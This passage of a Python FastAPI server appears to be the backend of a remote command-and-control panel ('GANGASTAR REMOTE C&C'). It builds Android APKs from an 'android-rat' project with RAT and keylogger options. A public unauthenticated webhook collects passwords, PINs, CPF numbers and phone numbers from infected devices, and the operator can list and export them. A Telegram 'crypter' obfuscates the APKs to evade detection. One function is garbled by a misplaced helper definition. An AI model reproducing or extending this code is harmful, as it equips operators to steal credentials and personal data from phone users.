        safe_name = "".join(c if c.isalnum() or c in "-_" else "_" for c in (b.app_name or "app"))
        candidates = [downloads_dir / f"{safe_name}_{build_id}.apk"]
    removed = 0
    for d in (downloads_dir, JOB_DOWNLOADS_DIR):
        for fp in candidates:
            try:
                target = d / fp.name
                if target.exists():
                    target.unlink()
                    removed += 1
            except Exception:
                pass
    for p in (
        JOB_RESULTS_DIR / f"{build_id}.json",
        JOB_QUEUE_DIR / f"{build_id}.json",
        JOB_QUEUE_DIR / f"icon_{build_id}.png",
    ):
        try:
            if p.exists():
                p.unlink()
        except Exception:
            pass
    db.delete(b)
    db.commit()
    return {"deleted": build_id, "removed_files": removed}

@app.delete("/api/apk-studio/builds")
async def clear_studio_builds(
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Exclui todos os apps criados pelo usuário: linhas do histórico, APKs em
    downloads/ (local + volume) e os artefatos por build (results/queue/ícone).

    Builds em voo (building/queued) também saem do histórico — mas o build que
    estiver rodando recria a própria linha ao persistir (ver _persist_build_status),
    então o app novo volta sozinho quando terminar."""
    from models import APKBuild
    builds = db.query(APKBuild).filter(APKBuild.owner_id == current_user.id).all()
    downloads_dir = Path(__file__).parent / "downloads"
    removed = 0
    for b in builds:
        # resolve o APK do build: orfão por app-name também sai — clear-all é
        # guloso de propósito (tudo do usuário some); as duas passadas do
        # list são pra resolução por card, não pra isso.
        candidates = []
        if downloads_dir.exists():
            for fp in downloads_dir.glob("*.apk"):
                fname = fp.name
                if b.build_id in fname or (b.app_name and b.app_name.replace(" ", "_") in fname):
                    candidates.append(fp)
        if not candidates:
            safe_name = "".join(c if c.isalnum() or c in "-_" else "_" for c in (b.app_name or "app"))
            candidates = [downloads_dir / f"{safe_name}_{b.build_id}.apk"]
        for d in (downloads_dir, JOB_DOWNLOADS_DIR):
            for fp in candidates:
                target = d / fp.name
                try:
                    if target.exists():
                        target.unlink()
                        removed += 1
                except Exception:
                    pass
        # artefatos por build no volume (espelho do job + pedido + ícone)
        for p in (
            JOB_RESULTS_DIR / f"{b.build_id}.json",
            JOB_QUEUE_DIR / f"{b.build_id}.json",
            JOB_QUEUE_DIR / f"icon_{b.build_id}.png",
        ):
            try:
                if p.exists():
                    p.unlink()
            except Exception:
                pass
        db.delete(b)
    db.commit()
    return {"deleted_builds": len(builds), "removed_files": removed}

# ========== PROJETOS DO APK STUDIO ==========

@app.get("/api/apk-studio/projects")
async def list_studio_projects(
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Lista todos os projetos do usuário"""
    from models import APKStudioProject
    
    projects = db.query(APKStudioProject).filter(
        APKStudioProject.owner_id == current_user.id
    ).order_by(APKStudioProject.updated_at.desc()).all()
    
    return [{
        "id": p.project_id,
        "name": p.name,
        "appName": p.app_name,
        "packageName": p.package_name,
        "projectType": p.project_type,
        "enableRat": p.enable_rat,
        "enablePayment": p.enable_payment,
        "enableKeylogger": p.enable_keylogger,
        "createdAt": _iso_utc(p.created_at),
        "updatedAt": _iso_utc(p.updated_at)
    } for p in projects]


@app.post("/api/apk-studio/projects")
async def create_studio_project(
    project_data: dict,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Cria novo projeto no APK Studio"""
    from models import APKStudioProject
    import uuid
    
    project_id = str(uuid.uuid4())[:12]
    
    project = APKStudioProject(
        project_id=project_id,
        owner_id=current_user.id,
        name=project_data.get("name", "Novo Projeto"),
        description=project_data.get("description", ""),
        project_type=project_data.get("projectType", "custom"),
        app_name=project_data.get("appName", "Meu App"),
        package_name=project_data.get("packageName", "com.meuapp"),
        icon_data=project_data.get("iconData", ""),
        screens_data=json.dumps(project_data.get("screens", [])),
        theme_data=json.dumps(project_data.get("theme", {})),
        enable_rat=project_data.get("enableRat", False),
        enable_payment=project_data.get("enablePayment", False),
        enable_keylogger=project_data.get("enableKeylogger", False)
    )
    
    db.add(project)
    db.commit()
    
    logger.info(f"[APK-STUDIO] Projeto criado: {project_id} por {current_user.username}")
    
    return {
        "id": project_id,
        "message": "Projeto criado com sucesso",
        "webhookUrl": f"/api/apk-studio/webhook/{project_id}"
    }


@app.put("/api/apk-studio/projects/{project_id}")
async def update_studio_project(
    project_id: str,
    project_data: dict,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Atualiza projeto existente"""
    from models import APKStudioProject
    
    project = db.query(APKStudioProject).filter(
        APKStudioProject.project_id == project_id,
        APKStudioProject.owner_id == current_user.id
    ).first()
    
    if not project:
        raise HTTPException(status_code=404, detail="Projeto não encontrado")
    
    # Atualiza campos
    if "name" in project_data:
        project.name = project_data["name"]
    if "appName" in project_data:
        project.app_name = project_data["appName"]
    if "packageName" in project_data:
        project.package_name = project_data["packageName"]
    if "screens" in project_data:
        project.screens_data = json.dumps(project_data["screens"])
    if "theme" in project_data:
        project.theme_data = json.dumps(project_data["theme"])
    if "enableRat" in project_data:
        project.enable_rat = project_data["enableRat"]
    if "enablePayment" in project_data:
        project.enable_payment = project_data["enablePayment"]
    if "enableKeylogger" in project_data:
        project.enable_keylogger = project_data["enableKeylogger"]
    
    db.commit()
    
    return {"message": "Projeto atualizado"}


@app.delete("/api/apk-studio/projects/{project_id}")
async def delete_studio_project(
    project_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Exclui projeto"""
    from models import APKStudioProject
    
    project = db.query(APKStudioProject).filter(
        APKStudioProject.project_id == project_id,
        APKStudioProject.owner_id == current_user.id
    ).first()
    
    if project:
        db.delete(project)
        db.commit()
    
    return {"message": "Projeto excluído"}


# ========== WEBHOOK PARA RECEBER DADOS DOS APKs ==========

@app.post("/api/apk-studio/webhook/{project_id}")
async def webhook_receive_data(
    project_id: str,
    request: Request,
    db: Session = Depends(get_db)
):
    """
    🎯 WEBHOOK PÚBLICO - Recebe dados dos APKs gerados
    Este endpoint NÃO requer autenticação pois é chamado pelos APKs dos clientes
    """
    from models import APKStudioProject, StudioCapturedData, StudioDataField
    from datetime import datetime
    
    try:
        # Pega dados da requisição
        data = await request.json()
        client_ip = request.client.host if request.client else "unknown"
        
        # Busca o projeto para pegar o owner_id
        project = db.query(APKStudioProject).filter(
            APKStudioProject.project_id == project_id
        ).first()
        
        if not project:
            logger.warning(f"[WEBHOOK] Projeto não encontrado: {project_id}")
            # Retorna sucesso mesmo assim para não dar erro no APK
            return {"status": "ok", "message": "received"}
        
        # Extrai device_info se presente
        device_info = data.pop("_device_info", None)
        
        # Salva os dados capturados
        captured = StudioCapturedData(
            project_id=project_id,
            owner_id=project.owner_id,
            data_json=json.dumps(data),
            device_ip=client_ip,
            device_info=json.dumps(device_info) if device_info else None
        )
        db.add(captured)
        
        # Atualiza/cria campos dinâmicos
        for field_name, field_value in data.items():
            if field_name.startswith("_"):
                continue  # Ignora campos internos
            
            # Detecta tipo do campo
            field_type = "text"
            if isinstance(field_value, (int, float)):
                field_type = "number"
            elif "@" in str(field_value):
                field_type = "email"
            elif field_name.lower() in ["senha", "password", "pin", "codigo"]:
                field_type = "password"
            elif field_name.lower() in ["cpf", "cnpj", "documento"]:
                field_type = "document"
            elif field_name.lower() in ["telefone", "phone", "celular"]:
                field_type = "phone"
            
            # Verifica se campo já existe
            existing_field = db.query(StudioDataField).filter(
                StudioDataField.project_id == project_id,
                StudioDataField.field_name == field_name
            ).first()
            
            if existing_field:
                existing_field.occurrences += 1
                existing_field.last_seen = utc_now()
            else:
                new_field = StudioDataField(
                    project_id=project_id,
                    field_name=field_name,
                    field_type=field_type,
                    field_label=field_name.replace("_", " ").title()
                )
                db.add(new_field)
        
        db.commit()
        
        logger.info(f"[WEBHOOK] ✅ Dados recebidos para projeto {project_id} de {client_ip}")
        logger.info(f"[WEBHOOK] 📦 Campos: {list(data.keys())}")
        
        return {"status": "success", "message": "Dados recebidos com sucesso"}
        
    except Exception as e:
        logger.error(f"[WEBHOOK] ❌ Erro ao processar dados: {e}")
        # Retorna sucesso para não dar erro no APK
        return {"status": "ok", "error": str(e)}


# ========== VISUALIZAÇÃO DE DADOS CAPTURADOS ==========

@app.get("/api/apk-studio/data/{project_id}")
async def get_captured_data(
    project_id: str,
    page: int = 1,
    limit: int = 50,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Lista dados capturados de um projeto"""
    from models import APKStudioProject, StudioCapturedData, StudioDataField
    
    # Verifica se o projeto pertence ao usuário
    project = db.query(APKStudioProject).filter(
        APKStudioProject.project_id == project_id,
        APKStudioProject.owner_id == current_user.id
    ).first()
    
    if not project:
        raise HTTPException(status_code=404, detail="Projeto não encontrado")
    
    # Busca dados com paginação
    offset = (page - 1) * limit
    
    total = db.query(StudioCapturedData).filter(
        StudioCapturedData.project_id == project_id
    ).count()
    
    data = db.query(StudioCapturedData).filter(
        StudioCapturedData.project_id == project_id
    ).order_by(StudioCapturedData.created_at.desc()).offset(offset).limit(limit).all()
    
    # Busca campos detectados
    fields = db.query(StudioDataField).filter(
        StudioDataField.project_id == project_id
    ).order_by(StudioDataField.occurrences.desc()).all()
    
    return {
        "total": total,
        "page": page,
        "limit": limit,
        "totalPages": (total + limit - 1) // limit,
        "fields": [{
            "name": f.field_name,
            "type": f.field_type,
            "label": f.field_label,
            "count": f.occurrences
        } for f in fields],
        "data": [{
            "id": d.id,
            "data": json.loads(d.data_json) if d.data_json else {},
            "deviceIp": esconder_ip(d.device_ip),
            "deviceInfo": json.loads(d.device_info) if d.device_info else None,
            "capturedAt": d.created_at.isoformat() if d.created_at else None
        } for d in data]
    }


@app.delete("/api/apk-studio/data/{project_id}")
async def clear_captured_data(
    project_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Limpa todos os dados capturados de um projeto"""
    from models import APKStudioProject, StudioCapturedData, StudioDataField
    
    # Verifica permissão
    project = db.query(APKStudioProject).filter(
        APKStudioProject.project_id == project_id,
        APKStudioProject.owner_id == current_user.id
    ).first()
    
    if not project:
        raise HTTPException(status_code=404, detail="Projeto não encontrado")
    
    # Limpa dados
    db.query(StudioCapturedData).filter(
        StudioCapturedData.project_id == project_id
    ).delete()
    
    db.query(StudioDataField).filter(
        StudioDataField.project_id == project_id
    ).delete()
    
    db.commit()
    
    logger.info(f"[APK-STUDIO] Dados limpos do projeto {project_id}")
    
    return {"message": "Dados limpos com sucesso"}


# ========== EXPORTAÇÃO DE DADOS ==========

@app.get("/api/apk-studio/data/{project_id}/export-csv")
async def export_data_csv(
    project_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Exporta dados capturados em CSV"""
    from models import APKStudioProject, StudioCapturedData
    import csv
    import io
    
    # Verifica permissão
    project = db.query(APKStudioProject).filter(
        APKStudioProject.project_id == project_id,
        APKStudioProject.owner_id == current_user.id
    ).first()
    
    if not project:
        raise HTTPException(status_code=404, detail="Projeto não encontrado")
    
    # Busca todos os dados
    data = db.query(StudioCapturedData).filter(
        StudioCapturedData.project_id == project_id
    ).order_by(StudioCapturedData.created_at.desc()).all()
    
    if not data:
        raise HTTPException(status_code=404, detail="Nenhum dado para exportar")
    
    # Coleta todos os campos únicos
    all_fields = set()
    for d in data:
        parsed = json.loads(d.data_json) if d.data_json else {}
        all_fields.update(parsed.keys())
    
    # Gera CSV
    output = io.StringIO()
    writer = csv.writer(output)
    
    # Header
    headers = ["id", "ip", "captured_at"] + sorted(list(all_fields))
    writer.writerow(headers)
    
    # Dados
    for d in data:
        parsed = json.loads(d.data_json) if d.data_json else {}
        row = [
            d.id,
            d.device_ip or "",
            d.created_at.isoformat() if d.created_at else ""
        ]
        for field in sorted(list(all_fields)):
            row.append(str(parsed.get(field, "")))
        writer.writerow(row)
    
    output.seek(0)
    
    return StreamingResponse(
        io.BytesIO(output.getvalue().encode('utf-8')),
        media_type="text/csv",
        headers={
            "Content-Disposition": f"attachment; filename=dados_{project_id}.csv"
        }
    )


@app.get("/api/apk-studio/data/{project_id}/export-json")
async def export_data_json(
    project_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Exporta dados capturados em JSON"""
    from models import APKStudioProject, StudioCapturedData
    
    # Verifica permissão
    project = db.query(APKStudioProject).filter(
        APKStudioProject.project_id == project_id,
        APKStudioProject.owner_id == current_user.id
    ).first()
    
    if not project:
        raise HTTPException(status_code=404, detail="Projeto não encontrado")
    
    # Busca todos os dados
    data = db.query(StudioCapturedData).filter(
        StudioCapturedData.project_id == project_id
    ).order_by(StudioCapturedData.created_at.desc()).all()
    
    export_data = [{
        "id": d.id,
        "data": json.loads(d.data_json) if d.data_json else {},
        "deviceIp": esconder_ip(d.device_ip),
        "deviceInfo": json.loads(d.device_info) if d.device_info else None,
        "capturedAt": d.created_at.isoformat() if d.created_at else None
    } for d in data]
    
    return StreamingResponse(
        io.BytesIO(json.dumps(export_data, indent=2, ensure_ascii=False).encode('utf-8')),
        media_type="application/json",
        headers={
            "Content-Disposition": f"attachment; filename=dados_{project_id}.json"
        }
    )


# ========== ESTATÍSTICAS DO PROJETO ==========

@app.get("/api/apk-studio/stats/{project_id}")
async def get_project_stats(
    project_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Retorna estatísticas do projeto"""
    from models import APKStudioProject, StudioCapturedData, StudioDataField
    from sqlalchemy import func
    from datetime import datetime, timedelta, timezone

def utc_now():
    return datetime.now(timezone.utc).replace(tzinfo=None)
    
    # Verifica permissão
    project = db.query(APKStudioProject).filter(
        APKStudioProject.project_id == project_id,
        APKStudioProject.owner_id == current_user.id
    ).first()
    
    if not project:
        raise HTTPException(status_code=404, detail="Projeto não encontrado")
    
    # Total de capturas
    total_captures = db.query(StudioCapturedData).filter(
        StudioCapturedData.project_id == project_id
    ).count()
    
    # Capturas hoje
    today = utc_now().replace(hour=0, minute=0, second=0, microsecond=0)
    captures_today = db.query(StudioCapturedData).filter(
        StudioCapturedData.project_id == project_id,
        StudioCapturedData.created_at >= today
    ).count()
    
    # Capturas últimos 7 dias
    week_ago = utc_now() - timedelta(days=7)
    captures_week = db.query(StudioCapturedData).filter(
        StudioCapturedData.project_id == project_id,
        StudioCapturedData.created_at >= week_ago
    ).count()
    
    # IPs únicos
    unique_ips = db.query(func.count(func.distinct(StudioCapturedData.device_ip))).filter(
        StudioCapturedData.project_id == project_id
    ).scalar()
    
    # Total de campos detectados
    total_fields = db.query(StudioDataField).filter(
        StudioDataField.project_id == project_id
    ).count()
    
    return {
        "projectId": project_id,
        "projectName": project.name,
        "totalCaptures": total_captures,
        "capturesToday": captures_today,
        "capturesWeek": captures_week,
        "uniqueDevices": unique_ips,
        "totalFields": total_fields,
        "webhookUrl": f"/api/apk-studio/webhook/{project_id}"
    }


# NOTA: Os endpoints de build do APK Studio estão definidos acima (linhas ~3418-3482)
# para evitar duplicação de rotas


# ==================== TELEGRAM CRYPTER API ====================

from telegram_crypter import telegram_crypter, get_telegram_status

@app.get("/api/telegram/status")
async def telegram_status(current_user: Operator = Depends(get_current_user)):
    """Retorna status da integração Telegram"""
    return get_telegram_status()

@app.post("/api/telegram/configure")
async def telegram_configure(
    data: dict,
    current_user: Operator = Depends(get_current_user)
):
    """
    Configura credenciais do Telegram
    Body: {api_id, api_hash, phone, bot_username}
    """
    if not current_user.is_admin:
        raise HTTPException(403, "Apenas admin pode configurar Telegram")
    
    api_id = data.get("api_id", "")
    api_hash = data.get("api_hash", "")
    phone = data.get("phone", "")
    bot_username = data.get("bot_username", "")
    
    if not all([api_id, api_hash, phone, bot_username]):
        raise HTTPException(400, "Todos os campos são obrigatórios")
    
    telegram_crypter.configure(api_id, api_hash, phone, bot_username)
    return {"status": "configured", "message": "Telegram configurado com sucesso"}

@app.post("/api/telegram/login")
async def telegram_login(current_user: Operator = Depends(get_current_user)):
    """Inicia processo de login no Telegram"""
    if not current_user.is_admin:
        raise HTTPException(403, "Apenas admin pode fazer login")
    
    result = await telegram_crypter.start_login()
    return result

@app.post("/api/telegram/verify-code")
async def telegram_verify_code(
    data: dict,
    current_user: Operator = Depends(get_current_user)
):
    """Envia código de verificação"""
    if not current_user.is_admin:
        raise HTTPException(403, "Apenas admin")
    
    code = data.get("code", "")
    if not code:
        raise HTTPException(400, "Código não fornecido")
    
    result = await telegram_crypter.submit_code(code)
    return result

@app.post("/api/telegram/verify-password")
async def telegram_verify_password(
    data: dict,
    current_user: Operator = Depends(get_current_user)
):
    """Envia senha 2FA"""
    if not current_user.is_admin:
        raise HTTPException(403, "Apenas admin")
    
    password = data.get("password", "")
    if not password:
        raise HTTPException(400, "Senha não fornecida")
    
    result = await telegram_crypter.submit_password(password)
    return result

@app.post("/api/telegram/disconnect")
async def telegram_disconnect(current_user: Operator = Depends(get_current_user)):
    """Desconecta do Telegram"""
    if not current_user.is_admin:
        raise HTTPException(403, "Apenas admin")
    
    await telegram_crypter.disconnect()
    return {"status": "disconnected"}

@app.post("/api/telegram/crypt-apk")
async def telegram_crypt_apk(
    data: dict,
    current_user: Operator = Depends(get_current_user)
):
    """
    Envia APK para o bot de crypter no Telegram (Apenas admin + Path sanitizado)
    """
    if not current_user.is_admin:
        raise HTTPException(403, "Apenas administradores podem utilizar o Crypter Telegram")
        
    apk_path = data.get("apk_path", "")
    if not apk_path:
        raise HTTPException(400, "Caminho do APK não fornecido")
        
    safe_name = os.path.basename(apk_path)
    server_dir = os.path.dirname(os.path.abspath(__file__))
    downloads_dir = os.path.abspath(os.path.join(server_dir, "downloads"))
    resolved_path = os.path.abspath(os.path.join(downloads_dir, safe_name))
    
    if not resolved_path.startswith(downloads_dir) or not os.path.exists(resolved_path):
        raise HTTPException(404, f"APK não encontrado: {safe_name}")
        
    result = await telegram_crypter.crypt_apk(resolved_path)
    return result
    
@app.get("/health")
async def health_probe():
    """Probe barato da liveness do NF: sem FS, sem DB, sem await de IO.
    (Antes caía no catch-all SPA e lia o index.html a cada probe; com o
    Gradle saturando a CPU única o probe estourava 30s e o NF reiniciava
    o container no meio do build.)"""
    return {"ok": True, "service": "gangstar-cc"}

@app.get("/{full_path:path}")
async def serve_spa_frontend(full_path: str):
    """
    Fallback SPA Router (React / Vite)
    Redireciona todas as sub-rotas frontend (ex: /win-builder, /win-device/...) para o index.html
    """
    if full_path.startswith("api/") or full_path.startswith("ws"):
        raise HTTPException(status_code=404, detail="Endpoint API não encontrado")
    
    server_dir = os.path.dirname(os.path.abspath(__file__))
    dist_index = os.path.join(server_dir, "web-dist", "index.html")
    if os.path.exists(dist_index):
        return FileResponse(dist_index, media_type="text/html")
    raise HTTPException(status_code=404, detail="Painel Web não encontrado")


# ==================== INICIALIZAÇÃO ====================

def _prewarm_shared_cache() -> None:
    """Pré-aquece /app/.apk_build_cache no boot (thread daemon, não bloqueia o uvicorn).

    Sem volume, cada restart zera o cache compartilhado e o primeiro build
    pagava cópia do projeto + seed do ~/.gradle no caminho crítico — com o
    Gradle frio em seguida, o build perdia a corrida pro restart de ~3min.
    Aqui a cópia/seed acontecem durante o grace do boot; o build reusa tudo.
    """
    try:
        import shutil as _sh
        from pathlib import Path as _P
        cache_dir = _P(__file__).resolve().parent / ".apk_build_cache"
        proj = cache_dir / "project"
        if not (proj / "gradlew").exists():
            src = _P(__file__).resolve().parent / "android-rat"
            if src.is_dir():
                def _ignore(directory, files):
                    return [f for f in files if f in ('.gradle', 'build', '.idea', '*.iml', '__pycache__') or f.endswith('.apk') or f.endswith('.dex')]
                _sh.copytree(src, proj, ignore=_ignore, dirs_exist_ok=True)
                logger.info("[PREWARM] projeto compartilhado copiado no boot")
        gh = cache_dir / ".gradle_user_home"
        try:
            gh.mkdir(parents=True, exist_ok=True)
            if not (gh / "caches").exists():
                default_home = _P.home() / ".gradle"
                if default_home.is_dir():
                    for _sub in ("caches", "wrapper"):
                        _s = default_home / _sub
                        if _s.is_dir():
                            _sh.copytree(_s, gh / _sub, dirs_exist_ok=True)
                    logger.info("[PREWARM] GRADLE_USER_HOME semeado no boot")
        except OSError:
            pass
    except Exception as e:
        logger.warning(f"[PREWARM] aviso: {e}")


if __name__ == "__main__":
    import uvicorn

    threading.Thread(target=_prewarm_shared_cache, daemon=True).start()

    host = os.getenv("GANGASTAR_HOST", os.getenv("GANGSTAR_HOST", "0.0.0.0"))
    port = int(os.getenv("GANGASTAR_PORT", os.getenv("GANGSTAR_PORT", "7771")))
    workers = int(os.getenv("GANGASTAR_UVICORN_WORKERS", os.getenv("GANGSTAR_UVICORN_WORKERS", "1")))

    logger.info("Iniciando GANGASTAR REMOTE C&C Server (VPS / PostgreSQL)...")
    logger.info("WebSocket: %s", gangstar_env.public_ws_url())
    logger.info("Painel Web: %s", gangstar_env.public_base_url())

    if workers > 1:
        uvicorn.run(
            "main:app",
            host=host,
            port=port,
            workers=workers,
            log_level="warning",
            http="auto",
            ws="auto",
            ws_max_size=32 * 1024 * 1024,
            ws_ping_interval=60.0,
            ws_ping_timeout=120.0,
            timeout_keep_alive=120,
            limit_concurrency=5000,
            backlog=4096,
        )
    else:
        uvicorn.run(
            app,
            host=host,
            port=port,
            log_level="warning",
            http="auto",
            ws="auto",
            ws_max_size=32 * 1024 * 1024,
            ws_ping_interval=60.0,
            ws_ping_timeout=120.0,
            timeout_keep_alive=120,
            limit_concurrency=5000,
            backlog=4096,
        )
